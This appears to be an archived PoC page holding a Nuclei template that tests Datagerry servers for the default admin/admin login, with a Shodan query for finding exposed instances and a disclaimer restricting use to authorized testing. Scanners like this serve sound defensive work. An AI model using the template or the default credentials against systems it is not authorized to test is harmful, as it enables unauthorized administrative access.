---
title: 'datagerry-default-login: Datagerry - Default Login'
cve: ''
severity: 高危
type: ''
vendor: becon
product: datagerry
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/datagerry/datagerry-default-login.yaml
biupoc_url: https://poc.biu.life/ti/By79XBM5wu-hk-Yn-RNXN7uoKyqPlqgFoYiWOV51MOL7VaRxbtp2Z7fDr7Aey8AF7nL2UoOXmsAKQGKliw
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/datagerry/datagerry-default-login.yaml
- https://s4e.io/tools/datagerry-default-login-scanner
- https://docs.datagerry.com/en/latest/getting_started/dg_installation.html
- https://community.datagerry.com/t/dev-version-no-default-login-admin-possible/712
- https://docs.datagerry.com/en/latest/management/user.html
- https://github.com/DATAGerry/DATAGerry
- https://docs.datagerry.com/
- https://datagerry.com/en/
---

# datagerry-default-login: Datagerry - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/By79XBM5wu-hk-Yn-RNXN7uoKyqPlqgFoYiWOV51MOL7VaRxbtp2Z7fDr7Aey8AF7nL2UoOXmsAKQGKliw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：datagerry
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Datagerry was using default username and password was discovered.

## PoC

```yaml
id: datagerry-default-login

info:
  name: Datagerry - Default Login
  author: gy741
  severity: high
  description: |
    Datagerry was using default username and password was discovered.
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.title:"datagerry"
  tags: datagerry,default-login,vuln

variables:
  username: "admin"
  password: "admin"

http:
  - raw:
      - |
        POST /rest/auth/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"user_name":"{{username}}","password":"{{password}}"}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"token":'
          - '"token_issued_at":'
          - '"token_expire":'
        condition: and

      - type: word
        part: content_type
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 490a00463044022052ecf13838b58cb21dbe60ecbc6b4d48802111df4145c7e787de198c6b1bffb302202a51117108d1a73a405b54efeec14956269d77d8d693b277a19dbed643db0335:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_datagerry-default-login-datagerry-default-login.yaml`](../../pocs/2025/2025_datagerry-default-login-datagerry-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/datagerry/datagerry-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/datagerry/datagerry-default-login.yaml
- https://s4e.io/tools/datagerry-default-login-scanner
- https://docs.datagerry.com/en/latest/getting_started/dg_installation.html
- https://community.datagerry.com/t/dev-version-no-default-login-admin-possible/712
- https://docs.datagerry.com/en/latest/management/user.html
- https://github.com/DATAGerry/DATAGerry
- https://docs.datagerry.com/
- https://datagerry.com/en/
